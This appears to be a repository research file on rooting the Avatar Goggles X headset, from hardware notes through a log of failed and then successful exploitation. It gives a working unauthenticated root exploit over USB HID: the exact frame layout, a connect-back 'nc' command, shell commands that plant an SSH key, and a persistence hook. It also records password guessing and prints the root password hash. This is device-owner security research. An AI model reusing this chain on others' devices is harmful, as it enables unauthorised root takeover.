# Avatar Goggles X — hardware and the DDR brick mode

> **Read this first:** root over USB HID **works** on the X; see
> [HID `ucmd` root](#hid-ucmd-root--confirmed-live-on-hardware-2026-12-12). Earlier sections that
> call it unconfirmed or non-responsive describe tries with a frame that was 4 bytes short.

Notes specific to the newer **Avatar Goggles X** main board (`VR-MAIN-PCB`,
AR9201 "Sirius"). The signing-key relationship to V1 is in
[`ota-signature.md`](ota-signature.md) (confirmed: X and V1 share the same
RSA-2048 OTA key). This file collects the X hardware and recovery specifics.

**Provenance:** the flash/recovery/DDR details below come from a single
unverified report (2026-09-22),
a one-unit account **not verified on our hardware**. Confirm flash ID and board
revision before relying on any of it. The SoC identity and partition layout are
**confirmed by us** from the X OTA images.

## Confirmed by us (from `AvatarX_Gnd_39.44.18.img`)

- SoC/platform: **AR9201 "Sirius"** (firmware strings: `ar9201_cam`,
  `AR9201-Codec-REE-V1`, `artosyn,sirius-dmc`, "Artosyn, Sirius Development
  Board").
- OTRA format, 15-partition set, and absolute flash offsets are **identical to
  V1** (`uboot0 0x740000`, `kernel 0x840000`, `userapp0 0x1060000`,
  `userapp1 0x1D60000`, `uiapp 0x2A60000`, `a7_rtos 0x3960000`; OTRA metadata
  offsets are these minus the 0x110000 boot region). See
  [`bootchain.md`](bootchain.md).
- OTA signing key = the V1 key (see [`ota-signature.md`](ota-signature.md)).

## External, unverified

### QSPI flash

- **Winbond W25Q01JV** (W25Q01JVIQ), **128 MiB**, 3.3 V SPI NOR, **WSON-8**.
  JEDEC ID `EF 40 21`.
- Pinout (top view, dot = pin 1): 1 `/CS`, 2 `DO/IO1/MISO`, 3 `WP#/IO2`,
  4 `GND`, 5 `DI/IO0/MOSI`, 6 `CLK`, 7 `HOLD#/RESET#/IO3`, 8 `VCC 3.3V`.
- Partitioned area ends at `0x03F60000`; the rest of the 128 MiB chip is `0xFF`.

### DDR — the key hardware difference from V1

- **Avatar X runs DDR4 @ 2400 MHz** (32-bit).
- V1 / the **alpha 20.22.4 SPL run DDR @ 2133 MHz** (cf. the alpha bootargs
  `ddr_freq=2133` in [`sd-boot.md`](sd-boot.md)).
- This difference is **invisible in the partition layout** and lives in SPL.

### Confirmed brick mode

Flashing firmware for a different hardware config **forced a DDR change**: the
resulting SPL (`U-Boot SPL 2017.07Arto`, DDR4 2133 MHz) could no longer probe
the flash — `QSPI: unrecognized JEDEC id`, `probe spi device failed!` — leaving
a brick recoverable only below Linux (SPI programmer).

> **Hard rule for X:** never write `spl0`/`spl1`, and never do a raw full-image
> write of **V1** firmware onto X — that overwrites X's 2400 MHz SPL with a
> 2133 MHz one and bricks it exactly this way. The **alpha OTA path is safe on
> this point**: the alpha OTA's partition list excludes `spl0/spl1`/romcode, so
> X's native SPL (and its 2400 MHz DDR bring-up) is preserved. See
> [`ota-signature.md`](ota-signature.md).

## Rooting stock X over USB (no flash, no solder)

Stock **Avatar Goggles X** (firmware 39.44.18) can be rooted over the internal
USB port for **permanent root SSH over Wi-Fi**, with no downgrade. The following
is our **inferred** reconstruction of the vector from this repo's own analysis;
it is confirmed in a later section.

### The vector: `ar_dbg_service` (confirmed in [`vtx-root.md`](vtx-root.md))

An **unauthenticated, root-privileged, network-reachable debug service** runs on
the goggles over the USB-RNDIS link:

- **Confirmed live on goggles:** `ar_dbg_service with RNDIS`, **TCP 9960/9963**
  ([`alpha-bootlog.md`](alpha-bootlog.md); started per
  [`bootchain.md`](bootchain.md)). On the VTX the same service is TCP:1234.
- **Unauthenticated**, reachable as soon as the host has an IP in
  `192.168.3.0/24` on the gadget interface.
- **Runs as root** and (static-analysis-confirmed on the VTX binary) exposes
  `dbg_handle_reg` = **arbitrary `/dev/mem` R/W**, plus `dbg_handle_sys`,
  `dbg_handle_bb` (baseband passthrough) and `dbg_handle_cam_tuning`; most
  sub-ops unexamined. 13-byte request header
  `FF 5A <b2> <type> <b4-5> <u32 len> <b10> <u16 cksum>`, `type` selects the
  handler (0 sys / 1 reg / 2 bb / 3 cam).

### Chain to permanent SSH (components already on stock)

1. `dropbear` SSH is already in the stock userapp
   ([`userspace-inventory.md`](userspace-inventory.md)).
2. It starts when `/factory/authorized_keys` exists → copied to `/root/.ssh`
   ([`vtx-root.md`](vtx-root.md)).

So an unauthenticated **root** primitive over USB only has to drop an
`authorized_keys` and enable dropbear → **persistent root SSH over Wi-Fi**.
This path requires **no memory-corruption exploit, no alpha flash, no
soldering, and no signature bypass**. (An alternative class — HID `upgd`/`ar_flash_program`,
[`vtx-root.md`](vtx-root.md) — can't be ruled out, but the debug-service path
fits the stated facts best.)

### Plan to confirm on the goggles (staged; read-only first)

Prereqs: internal USB connected; host `192.168.3.1/24` on the gadget iface; a
recovery path ready in case a write op destabilizes the device. No flashing and no soldering are needed for this
path.

1. **Reach the service (read-only).** `nc`/socket to `192.168.3.100:9960` and
   `:9963`. Send the `type=2` `get_sw_ver` (`0x61`) and `get_chip_id` (`0x64`)
   requests (header + checksum per `vtx-root.md`); a `39.44.18` / chip-id reply
   confirms the goggles speak the same protocol as the VTX `:1234` service.
   Adapt `walksnail-handoff/scratch/dbgprobe2.py` / `tools/vtx-*` framing.
2. **Map the dispatcher.** Confirm the 4-entry `type` jump table is present in
   the goggles' `ar_dbg_service` binary (pull it from the extracted userapp;
   `arm-linux-musleabihf-objdump -d -M force-thumb`). Enumerate `dbg_handle_sys`
   (`type=0`) sub-ops — a **file-write / command op there is the clean root
   primitive**, preferable to raw `/dev/mem`.
3. **Pick the safest write primitive.** Prefer a `dbg_handle_sys` file/exec op
   if one exists; fall back to `dbg_handle_reg` `/dev/mem` R/W only with care —
   `vtx-root.md` records a live `dbg_handle_reg` **write** test where the VTX
   stopped responding (cause unconfirmed). Read-only `/dev/mem` is safe; writes
   are the risk.
4. **Install persistence.** Write `/factory/authorized_keys` (our pubkey),
   trigger the dropbear start path, verify `ssh root@192.168.3.100`. Keep it to
   files under `/factory`/`/root/.ssh`; do not touch flash partitions.

Expected result: root SSH on stock X with **nothing flashed** — strictly safer
than the alpha path, and fully in-repo. Confidence:
**service + primitive confirmed on the VTX binary and the service confirmed
live on the goggles; the goggles `9960/9963` command map and the exact
file-write op are unconfirmed** — step 1–2 settle that before any write.

### Live confirmation on stock X hardware (2026-12-12) [CONFIRMED, read-only]

Run against a real Avatar Goggles X, stock firmware 39.44.18, over the internal
USB RNDIS link (host `192.168.3.1/24`, goggles `192.168.3.100`). No writes were
sent; only reachability and a `get_sw_ver` read.

- **USB mode behaviour:** the RNDIS gadget (`1d6b:0104`, product "Sirius",
  `rndis_host`) is present only in **gadget mode**. On USB power alone the unit
  hangs at the logo but *does* expose the gadget; once fully booted on **main
  power** the internal USB flips to **host mode** and the gadget disappears
  (no device on the bus). **Reseating the USB cable while booted** brings the
  gadget back. The host IP must be re-added after each re-enumeration (the
  interface name changes, e.g. `enp14s0u2`; NetworkManager flushes a manual
  address unless the iface is set `managed no` first).
- **Open TCP ports on `192.168.3.100`:** `22` (dropbear SSH, already
  listening), `9960`, `9963`, `1234` (`ar_dbg_service`). `8080` (web UI) is
  refused — not running on stock X.
- **`ar_dbg_service` protocol is live on `:1234`** (same as the VTX). A
  `get_sw_ver` read returned the version/build string:
  `39.44.18\ngOBJ_VERSION=1\ngDEP_VERSION=0...`. Working request frame
  (13-byte header + body), confirmed:
  `FF 5A 00 02 00 00 <u32 body_len> 00 <u16 cksum> <body>`, where
  `cksum = sum(body) & 0xFFFF` and `body = 61` (cmd `get_sw_ver`). The reply is
  the same header shape with `type=2`, a `0x28`-byte payload carrying the
  string.
- **`:9960` and `:9963` behave differently** — they **echoed the request back**
  (header with recomputed checksum, no version payload) rather than answering
  `get_sw_ver`. So the functional `ar_dbg_service` info/handler endpoint is
  **`:1234`**; `9960/9963` are a different service (echo/keepalive or another
  handler) and need separate mapping.

**Net:** the unauthenticated `ar_dbg_service` is live and responsive on stock
X at `:1234`, exactly as the root-vector hypothesis predicts.

### Static map of the X `ar_dbg_service` binary (2026-12-12) [CONFIRMED]

Extracted the X userapp from `AvatarX_Gnd_39.44.18.img`
(`tools/otra_extract.py` with nix `lzo` → `jefferson` on the JFFS2) and
disassembled `/usr/bin/ar_dbg_service` (30768 bytes — same size as the inventory
build; ELF32 ARM Thumb-2; retains dynamic symbols for the handler names).
Analysed with nix `llvm-objdump --triple=thumbv7`. The service runs as **root**,
is **unauthenticated**, and the `type` byte selects the handler:

- **`type=0` `dbg_handle_sys`** (`0x151dc`): a sys-info op; **OTP read/write**
  via `/dev/ar_otp` (loads the `arotp` module with a *fixed* `system()` script;
  OTP is permanent efuse — do not write); and fixed-path config R/W. A generic
  `write_file(path,buf,len)` (`0x12394`, mode `w+`) and `read_file` (`0x12414`)
  exist, but every caller passes a **fixed** `/factory/*.json` path — no
  client-controlled path.
- **`type=1` `dbg_handle_reg`** (`0x14844`): **arbitrary `/dev/mem` read and
  write** (page-align + `mmap` + load/store), two sub-modes (discrete pairs /
  contiguous block), read vs write by the body's first byte. This is the one
  usable root primitive.
- **`type=2` `dbg_handle_bb`** (`0x13b80`): `get_sw_ver` (0x61, live-confirmed),
  `get_chip_id` (0x64), `write_sn` (0xe0), baseband passthrough, etc.
- `type=3` `dbg_handle_cam_tuning`.

**Both `system()` sites** (`0x15294`, `0x15338`) load the **same fixed** string
(`n=$(lsmod|grep -c arotp); if [ $n -eq 0 ]; then ...`); **all `popen()` sites**
(`client_usb_check_if_connect` etc.) use fixed commands. **No command
injection, and no arbitrary-path file write** is exposed. Therefore **root must
go through the `/dev/mem` R/W primitive** (`dbg_handle_reg`), not a file drop or
a shell op.

### Weaponization status and the risk boundary

Turning arbitrary physical `/dev/mem` R/W into persistent root SSH is the
**delicate step**: `/dev/mem` **reads are safe**, but a `/dev/mem` **write**
already hung the VTX once ([`vtx-root.md`](vtx-root.md)), and a bad physical
write can brick. The standard routes (patch kernel `cred`/`call_usermodehelper`)
need the **X kernel's symbol addresses** — and the X `39.44.18` OTA ships **no
kernel** (`kernel upgrade=0`), so the kernel binary isn't in the image; it would
have to be dumped live via `/dev/mem` reads first.

**Prerequisites before any `/dev/mem` write on hardware:** a recovery path
ready, plus a read-only `/dev/mem` pass to locate a safe target. Nothing past read-only has
been attempted.

### Read-only `/dev/mem` probe on hardware (2026-12-12) [de-risk, partial]

Probed TCP:1234 live on stock X, read-only, bodies always `body[0]=0x02`
(READ; never `0x00`=WRITE). Findings:

- The service is **stable** under many read requests — no crash/hang. The read
  path is safe on this unit.
- `dbg_handle_reg` READ request format decoded and confirmed from disasm:
  header `byte[3]=0x01`; `body = [0x02][submode=0x00] + u32 LE addresses`
  (addr at `body+2+i*4`; `count=(len-2)>>2`); reply echoes `[addr][value]` per
  entry. Header byte[4] is a per-request counter, not a status.
- **But every type=1 read returned an empty reply** (`len=0`, counter
  increments), for RAM `0x80000000`, ROM `0x0`, and MMIO alike — no data.
- Static evidence: the TCP:1234 dispatcher (`0x148d4`) **only handles
  `type==2`** (`dbg_handle_bb`) and errors for every other type.

**CONFIRMED (type-coverage probe, 2026-12-12): TCP:1234 on stock X wires only
`dbg_handle_bb` (type=2).** A read-only probe across types gave: type=2 returns
53 bytes of real data (`get_sw_ver`); **type=1 (`reg`), type=0 (`sys`), type=3
(`cam`), and an invalid type=0x7f all return the identical empty 13-byte ack**
(type byte echoed, counter incremented, `len=0`). So `dbg_handle_reg`
(`/dev/mem` R/W), `dbg_handle_sys`, and `dbg_handle_cam_tuning` are **NOT
network-reachable** — the TCP dispatcher (`0x148d4`) handles only type==2 and
errors for everything else.

Consequences:
- The unauthenticated root **`/dev/mem` primitive is not exposed over the
  network** on stock X (unlike the VTX at `:1234` / the repo's prior
  assumption). This materially **lowers** the stock network-attack risk.
- What *is* network-reachable, unauthenticated, is `dbg_handle_bb`:
  version/chip-id reads, **`write_sn` (0xe0)**, and the **baseband passthrough**
  (`ar_bb_rpc_l2r_msg`). A write primitive (`write_sn`) and an RPC into the A7
  RTOS are exposed — worth their own review — but not a Linux-root primitive.
- **Root must be reached via another channel.** The leading candidate is the
  USB **HID** service (`test_hid_service`: `upgd`/`prpa`/`file`/`ucmd`, and
  possibly a HID dispatcher that *does* wire `reg`/`sys`), per
  [`vtx-root.md`](vtx-root.md). Mapping the HID dispatcher in the X userapp
  (static, off-device) is the next step.

### Static map of the X `test_hid_service` binary (2026-12-12) [CONFIRMED]

`/usr/bin/test_hid_service` from the X `userapp0` (ELF32 ARM Thumb-2, musl/C++,
stripped). It `open("/dev/hidg0", O_RDWR)` and loops on `read(fd, buf, 0x400)`.
Commands are a 4-char tag at `buf[0:4]`, gated by **message length**:

- **`ucmd` (len `0x104` = 260), handler `0x150cc`:** matches `buf[0:4]=="ucmd"`,
  then **`popen(buf+4, "r")`** — the 256 bytes after the tag are run as a shell
  command **as root**, and the command's stdout is read back (`fgets`, 0x1d0
  buf) and returned over HID. Prints `command success!` / `cammend fail!`.
  **No token or auth in this path.** → the unauthenticated root RCE.
- **`file` (len `0x108` = 264), handler `0x15208`:** matches `"file"`, then
  `sprintf(path, "%s/%s", "/tmp", name)` and `fopen(path, "wb")`, writing the
  received bytes. `name` is attacker-controlled; the fixed prefix is `/tmp`, so
  `name = "../root/.ssh/authorized_keys"` (etc.) **traverses out → arbitrary
  root file write.**
- **`upgd` / `prpa` (handler region `0x17a46`):** firmware path —
  `libar_flash.so`/`ar_flash_program`, `/tmp/ota-prepare.sh`, and the
  `token=%s&file=%s&action=%s&offset=%d&length=%d` updater protocol (that token
  belongs here, **not** to `ucmd`/`file`). **Writes flash; can brick. Do not
  touch** without a recovery path.

**Conclusion: stock X is rooted via HID `ucmd` → `popen`, not `/dev/mem` over
TCP.** This is exactly the Linux-root primitive TCP:1234 lacks.

**Reusable tool:** [`tools/vtx-hid-ucmd.py`](../tools/vtx-hid-ucmd.py) already
builds the exact 260-byte `ucmd` frame (`b"ucmd" + payload.ljust(256)` padded to
the 1024-byte report) and writes it to the `Artosyn Sirius` (`1D6B`) hidraw —
the X binary is the same family, so it applies directly to the goggles.

**Next read-only de-risk on hardware:** send `ucmd id` (or `ucmd cat
/etc/passwd`) over the goggles hidraw and read the response — proves RCE + root
with **no write**. Only after that, and with a recovery path in
place, does the write step (append a key to `/factory/authorized_keys` / start
dropbear — see [chain below](#chain-to-permanent-ssh-components-already-on-stock))
happen, and it needs explicit go-ahead.

### Reconstructed HID wire protocol (2026-12-12) [CONFIRMED from binary]

Full framing, recovered statically from `test_hid_service` (resolves what
[`vtx-root.md`](vtx-root.md) left "unresolved"). On stock X the HID gadget is
`/dev/hidraw8` → `Artosyn Sirius` (`1D6B:0104`); report descriptor: **OUTPUT
report 1024 B (host→device), INPUT report 512 B (device→host)**, usage page
`0x8c`, no report ID.

Outer report (parser `0x15748` + main loop `0x15efc`):

| off | field | value for a single message |
|--:|---|---|
| `0x00` | 8-byte **magic** | `ff 55 ff aa 41 52 54 4f` (`\xff\x55\xff\xaa"ARTO"`) |
| `0x10` | u32 len | ≤ `0x400` |
| `0x14` | u32 chunk count | ≤1 → single-chunk path |
| `0x18` | u32 chunk index | 0 |
| `0x1c` | u8 type | **1** (required; else "recv type N" reject) |
| `0x24` | message | see below |

Message (dispatcher `0x15790`): `[u16 cmd][u16 offset≤0xb][u32 total_len]` then
data at `msg+offset`. `cmd` indexes the static table at `0x7a270` (12-B entries,
handler at `+8`): **`cmd 3` → `ucmd` (`0x150cc`, `popen`)**, `cmd 1` → `file`
(`0x15208`), plus cmds 0,2,5–10. The handler is called with
`(data = payload+offset, len = payload_len − offset)`; the `ucmd` handler
requires `len == 0x104` (260) and `data[0:4]=="ucmd"`. TX/response and >476-B
reassembly go through `0x15a78` (476-B = `0x1dc` chunks); responses return as
`cmd 3` INPUT reports.

RX validation set (authoritative, from the binary): the parser `0x15748` checks
only the 8-B magic; the loop checks `type==1`, `len≤0x400`, `count≤1`; `0x15790`
checks `cmd≤0xff`, `offset≤0xb`, and `table[cmd].handler != 0`. **No checksum or
`[0x8]`/`[0xc]` validation on RX** — the byte-sum at `0x1570c` (and fields `[0x8]`,
`[0xc]`, `[0x20]`) are written only by the sender (`0x15a78`, callers `0x15ba6`/
`0x15c96`), never verified on receive. So a minimal frame (magic + `[0x1c]=1` +
`[0x10]` + `[0x14]=1`, message `cmd=3`/`offset=8`/`"ucmd"+256`) is complete.

**Live attempts (read-only, `cmd 3` only, device stable throughout):**

- Via **hidraw** (`/dev/hidraw8`): every framing silent. Cause: Linux hidraw/
  usbhid pads the OUT write up to the declared 1024-B report size, so the device
  read saw the wrong length.
- Via **raw libusb** (ctypes, interrupt-OUT ep `0x02`, bypassing padding): the
  304-B frame is **delivered** (`transferred=304`, `rc 0`) — confirming the frame
  is accepted at USB level. But the IN endpoint (`0x83`) returns only timeouts
  (`rc −7`), and a `ucmd 'echo … | nc 192.168.3.1 9999'` connect-back to a host
  listener never arrived → **the command did not execute.**

Since `f_hid` must return the actual transfer length (otherwise no fixed-length
HID command, vendor's included, could ever work), the delivered-but-silent
result points **device-side, not at the frame**. Leading hypothesis: on this
booted unit **`test_hid_service` is not consuming `/dev/hidg0`** (the gadget node
exists, but the userspace reader may be inactive or a different process owns the
endpoint). Confirming this needs device visibility we don't have host-side
(serial console, or a shell to check `ps`/who holds `hidg0`). The `ucmd`→`popen`
primitive is **confirmed present in the firmware**; live reachability over HID is
**not yet confirmed on hardware** and is blocked by this device-side unknown, not
by the wire format (which is fully reconstructed).

**Early-boot probe (2026-12-12):** on power-cycle the HID gadget does **not**
appear until **~19 s** (full boot) — there is no pre-UI window where the gadget
exists but the UI has not yet started. 108 frame sends across the re-enumeration
produced **no IN response**. So the `ucmd` channel is non-responsive in every
boot state reachable from the host. Conclusion: the no-solder/no-flash USB `ucmd`
root vector does **not reproduce on this stock X unit from the host**, read-only.
Remaining realistic root paths now require device-side access we don't have —
a **UART console** (to see whether `test_hid_service` reads `hidg0`, or to get
root directly) or the **alpha-OTA flash** route (needs a recovery path first). Worth a cheap last host-side check: a full TCP port scan of
`192.168.3.100` for any shell/ssh/telnet/adb/http service beyond `:1234`.

## Network attack surface on stock X (2026-12-12) [CONFIRMED, live]

Full TCP scan of `192.168.3.100` (RNDIS), stock 39.44.18, unauthenticated:

| Port | Service |
|---|---|
| **22** | **`dropbear_2019.78` SSH** — the root target (needs key in `authorized_keys` or the root password) |
| **80** | webui — GoAhead embedded in **`ar_fpv_upgrade`** (runs as **root**) |
| 554 | RTSP (`live555MediaServer`) |
| 1234 / 9960 / 9963 | `ar_dbg_service` (`:1234` = `bb`-only; `:9960/:9963` echo our bytes, not `/dev/mem`) |
| 6223 / 6224 / 6226 / 8060 | Walksnail internal |

`dbclient` + `dropbear` are both in the image (`usr/sbin/dropbear`, `usr/bin/dbclient`).

### webui JSON backend (`ar_fpv_upgrade`, root, unauthenticated)

`POST /ajaxcom` with form field `szCmd=<JSON>`; replies `{"nRetVal":0,...}`.
Confirmed live: `{"SysQuery":{"version":{}}}` →
`Goggles_SN AvatarX_026A69`, `HW 4.0`, `SW 39.44.18`. Command vocabulary (from
the shipped JS):

- `SysCtrl`: `reboot`, `updatereboot`, `default`, `settime{dwYear,byMonth,…}`,
  `gassdcardformat`, `vtxsdcardformat`, **`SDDeleteFile{szFileName:"<dir>/<name>"}`**
  (attacker-controlled path string — delete, and a command-injection candidate).
- `SetEnv`/`GetEnv`: video/env params. `SysQuery`: version.
- `GET /disk/<name>`: SD file download. **`../` traversal blocked** by GoAhead
  (400/404) — no HTTP-layer arbitrary read.
- `POST /uploadfile` (multipart, `szUpLoadType=ImportUpdate`): firmware import →
  flash (`ar_flash_program`). "Upload directory is %s" string suggests uploads
  land in a dir; whether the filename is attacker-controlled/traversable (→ a
  clean arbitrary-file write to drop an SSH key) is the **next static target**.

`system`/`popen`/`execve` are all imported by `ar_fpv_upgrade`. AGENTS.md notes
the binary has a `chmod`/`rm -rf` **filename injection** on the SD path (seen on
VTX; the literal `chmod`/`rm` templates were not found as plain strings in this
X build — handler needs disassembly to confirm the exact reachable sink).

**This is now the leading root path:** an unauthenticated root primitive in the
webui (SDDeleteFile command-injection, or a `/uploadfile` arbitrary-write), used
to drop a key into `authorized_keys` → `dropbear` SSH on `:22` → root. No HID,
no `/dev/mem`, no flashing. All remaining steps are **writes** and need explicit
go-ahead plus a recovery path in place. Next **read-only** step:
disassemble the `/uploadfile` and `SDDeleteFile`/`settime` handlers in
`ar_fpv_upgrade` to pick the cleanest sink before any live write.

### Static analysis of the webui root binary (2026-12-12) [CONFIRMED]

Disassembled `ar_fpv_upgrade` (GoAhead, Thumb-2, runs as root). Result: **its
Linux-side, webui-reachable code has no exploitable RCE / arbitrary-write.**

- Every `system()` in the binary (27 sites) uses a **fixed string** — GPIO/LED
  (`echo 1 > /sys/class/gpio/gpioNN/value`), `"ar ota exit"`, `/tmp/mountgui.sh`.
  None take `websGetVar`/JSON input. No command injection.
- `POST /uploadfile` requires `szUpLoadType == "ImportUpdate"` → `webs_upgrade_process`,
  which flashes via the firmware path; the upload temp name is GoAhead-managed
  (not attacker-controlled), so it is **not** an arbitrary-filename write — it is
  only the OTA flash path. The binary contains **LibTomCrypt RSA + SHA-256** and
  OTA version checks, i.e. the upgrade **verifies the OTRA signature** (same
  scheme as `otra_verify.py`) → a modified/unsigned image is rejected.
- The `SysCtrl`/`SetEnv`/`GetEnv` JSON subcommands (`SDDeleteFile`, `settime`,
  `gassdcardformat`, `QueryRecord`, `VideoParam`, …) are **not** literal strings
  in any userapp binary — the `ajaxcom` handler relays them over ICC to the **A7
  RTOS**, which executes device control. So the unauthenticated webui JSON API is
  **not a Linux-root primitive**; it is an RTOS control channel.

**Net: no host-reachable, read-only-discoverable Linux-RCE on stock X.** The
webui (root) is clean on the Linux side; `/uploadfile` is signature-checked
flash; `ar_dbg_service` is `bb`-only on `:1234` and echo-only on `:9960/:9963`;
HID `ucmd` is non-responsive. Root on this unit now requires **device-side
access**: a **UART console** (cleanest, and the repo's standing gap), or a
**signed-image flash** (alpha→root), which needs a recovery path first and
carries the DDR/SPL brick risk (and there is no X-specific alpha).

### No-hardware avenues tried and exhausted (2026-12-12)

- **SSH password guessing** (`:22`, dropbear 2019.78): negotiation works, password
  auth **is** enabled (`publickey,password`), but `root` with
  `artosyn/root/admin/<blank>/walksnail/avatar/12345678/88888888/sirius/fatshark`
  all `Permission denied`. The account uses the uncracked `$1$ShTcuFXK$…` hash.
  (OpenSSH 10 needs `-oHostKeyAlgorithms=ssh-rsa` to talk to this dropbear.)
- **Other ports:** `:554` = `live555` RTSP (media only). `:6223/6224/6226/8060`
  = binary control protocols served by **`fpv_grd_service`** (sockets
  `thread_listen_socket_server_task`/`fpv_grd_ui_socket_server_init`) — no text
  response; would need protocol reversing.

### `fpv_grd_service` static analysis (2026-12-12) [CONFIRMED]

Disassembled the control daemon behind `:6223/6224/6226` (35 KB, root). It
imports `system`/`popen`/`open`, but **no attacker string reaches a shell**:

- `fpv_set_snr_comb`: `popen`/`system` of `devmem 0x6068027 8 32 0x%x` /
  `devmem 0x60680234 32 0x%08x` — register pokes, **numeric value only**.
- `system`: `killall fpv_beep_service`, `/local/usr/bin/test_pwm …` — **fixed**.
- `open`: `/dev/mem` (register access), `/dev/ttyS%d` — fixed/numeric.
- Socket protocol sets **numeric** video params (`fpv_video_cmd_set_*`,
  record start/stop); both `recv()` calls pass `len == buffer size`
  (0x4000, 0x400) → no trivial overflow. The only conceivable network angle left
  is a length-field-driven `memcpy` overflow + ARM ROP (no-ASLR exploit dev) —
  high-effort, uncertain, not a clean primitive.

**All three network daemons are now covered and none exposes a string→shell or
arbitrary-write primitive:** `ar_dbg_service` (bb-only), `ar_fpv_upgrade`
(fixed-string + signed flash), `fpv_grd_service` (fixed/numeric). Network
software root on stock X is exhausted short of memory-corruption exploit dev.

**Without device-side access and without the root password, stock-X root via
software is currently blocked:** `:22` needs a key (no write primitive exists) or the
password (uncracked); no RCE in any reachable service; `/uploadfile` is
signature-checked; the only root-giving signed image (alpha) bricks X on SPL/DDR.
Remaining avenues are all high-effort/uncertain: reverse `fpv_grd_service`'s
socket command set, reverse the A7 RTOS `SetEnv`/`SysCtrl` handlers, obtain a
kernel-containing X image to crack `/etc/shadow`, or UART (login-locked on
stock).

## HID `ucmd` root — CONFIRMED LIVE ON HARDWARE (2026-12-12)

Ran the corrected [`tools/goggles-hid-ucmd.py`](../tools/goggles-hid-ucmd.py)
against the user's stock Goggles X (`1d6b:0104` iface 02, `/dev/bus/usb/001/073`,
fw 39.44.18):

```
ucmd id        -> uid=0(root) gid=0
ucmd uname -a  -> Linux art_sirius 4.9.38 #4 SMP Thu Mar 21 10:15:01 CST 2024 armv7l GNU/Linux
```

Unauthenticated **root** code execution over USB HID, no flash/solder. The reply
is an ARTO frame; command stdout starts at **0x30** (the device alternates output
frames with empty ack frames — read a few and take the non-empty one). Response
header seen: `[0x10]` reply length, `[0x14]=1`, `[0x1c]=1`, `[0x24]=03`,
`[0x26]=0x0c`, output at `[0x30]`.

### Root SSH installed + persisted — DONE ON HARDWARE (2026-12-12)

Full root achieved on the user's stock Goggles X, no flash/solder:

1. **Key enroll (via `ucmd`):** generated `~/.ssh/goggles_x_rsa` (RSA-2048;
   dropbear 2019.78 predates ed25519), wrote the 405-char pubkey into
   `/root/.ssh/authorized_keys` in ~180-char `ucmd` chunks (payload cap 256).
   Gotcha: dropbear rejects pubkey auth unless `/root` is not group-writable —
   stock `/root` is `drwxrwxr-x`, so `chmod 700 /root /root/.ssh` is required.
   After that, `ssh root@192.168.3.100` works.
2. **Persistence (via SSH):** `/root` is the RAM rootfs (wiped each boot), so the
   key lives on `/local` (JFFS2, mtdblock17) and is restored at boot:
   - `/local/.sshkey/authorized_keys` — the pubkey
   - `/local/.sshkey/sshkey.sh` — `chmod 700 /root; mkdir -p /root/.ssh; cp key; chmod`
   - `/local/.sshkey/run.sh.orig` — pristine `run.sh` backup (sha `f22c997f…2517f6`)
   - a 3-line hook inserted into `/local/shell/run.sh` **before the first
     standalone `exit`** (line 432), after the USB-gadget (136) and dropbear
     (139) start so recovery stays available; validated with `sh -n`, atomic
     `mv`. Hooked run.sh sha `3237cf15…33f7e`.

   **Rollback:** `cp /local/.sshkey/run.sh.orig /local/shell/run.sh` (or delete the
   `# SSHKEY begin`…`end` block). Power-cycle to confirm (never software-reboot).

Host-side: `ssh goggles-x` (alias in `~/.ssh/config`, `HostKeyAlgorithms ssh-rsa`,
`PubkeyAcceptedAlgorithms +ssh-rsa`). Confirmed: `uid=0(root)`, `art_sirius`,
kernel 4.9.38 armv7l.

**Root password hash recovered** (now via root read; was unknown in §5.4):
`root:$1$ShTcuFXK$uvha4kRPm.fu7REVAQLNt1` in `/etc/passwd` (no `/etc/shadow`).
Not needed — key auth is used — but kept for the record / offline cracking.

## The confirmed root vector — HID `ucmd` frame (2026-12-12) [CONFIRMED]

The exact HID `ucmd` frame and the full key-drop root chain — this resolves the
whole X-root question and explains why our earlier HID attempt failed.

**Driver:** Zadig binds **WinUSB** to USB `1D6B:0104` **interface 02 (MI_02)** —
the HID-gadget interface (EP OUT `0x02`, EP IN `0x83`). "Never touch interface
00." Then raw `WinUsb_WritePipe`/`ReadPipe` on it.

**Primitive:** HID **`ucmd` → `popen` as root** — exactly the path in
[`vtx-root.md`](vtx-root.md), NOT `ar_dbg_service`. The frame builder
(`calloc(0x134)`, two identical copies at `.text` 0x327c / 0x411b) is decisive:

```
ucmd frame = 308 (0x134) bytes, little-endian, NO HID report-ID, NO padding:
  [0x00] ff 55 ff aa 41 52 54 4f   magic  "\xff U \xff \xaa A R T O"
  [0x10] 34 01 00 00               u32 total length = 0x134 (308)
  [0x14] 01                        chunk count = 1
  [0x18] 00 00 00 00               chunk index = 0
  [0x1c] 01                        type = 1
  [0x24] 03                        cmd id = 3 (ucmd)
  [0x26] 0c                        offset-to-tag = 0x0c  (tag at 0x24+0x0c=0x30)
  [0x28] 01                        flag = 1
  [0x30] 75 63 6d 64               "ucmd"
  [0x34] <command string, NUL-padded, max 256 B (0x134-0x34)>
all other bytes 0. Sent as one interrupt-OUT of 308 B on EP 0x02; reply on 0x83.
```

A self-test builds `ucmd` + `"id"` and checks `buf[0x30]=="ucmd"` &&
`buf[0x34:0x36]=="id"` → confirms tag@0x30, payload@0x34.

**Why our earlier HID attempt did nothing** (see "libusb delivery" above): we put
the `"ucmd"` tag at **0x2c** (offset field = 8) and sent **304** bytes. The
device reads the tag at **0x30** (offset `0x0c`); it saw zeros and dropped the
frame. Off by 4 bytes — not a device-side blocker. The gadget at full boot DOES
consume `/dev/hidg0`; our frame was simply malformed. Corrected sender:
the corrected [`tools/goggles-hid-ucmd.py`](../tools/goggles-hid-ucmd.py) (308-B frame, read-only `id` default).

**Full root chain:**

1. **Bootstrap over USB `ucmd`** — a *sequence* of short (≤256 B) root commands,
   each in its own 308-B frame, appends the PC's SSH pubkey to
   `/root/.ssh/authorized_keys` (keeps `authorized_keys.before-enroll` backup):
   ```sh
   umask 077; mkdir -p /root/.ssh; chmod 700 /root /root/.ssh
   rm -f /root/.ssh/wsxr_key.new
   umask 077; printf '%s' 'ssh-rsa ' > /root/.ssh/wsxr_key.new
   printf '%s' '<base64 pubkey chunk>' >> /root/.ssh/wsxr_key.new   # repeated
   printf '\n' >> /root/.ssh/wsxr_key.new; chmod 600 /root/.ssh/wsxr_key.new
   grep -Fqx -f /root/.ssh/wsxr_key.new /root/.ssh/authorized_keys 2>/dev/null \
     || cat /root/.ssh/wsxr_key.new >> /root/.ssh/authorized_keys
   chmod 600 /root/.ssh/authorized_keys
   ```
2. **SSH in as root** — `dropbear:22` already listens; the key is now trusted.
   SSH is invoked as `ssh -F <state>/ssh_config …` with a pinned host key
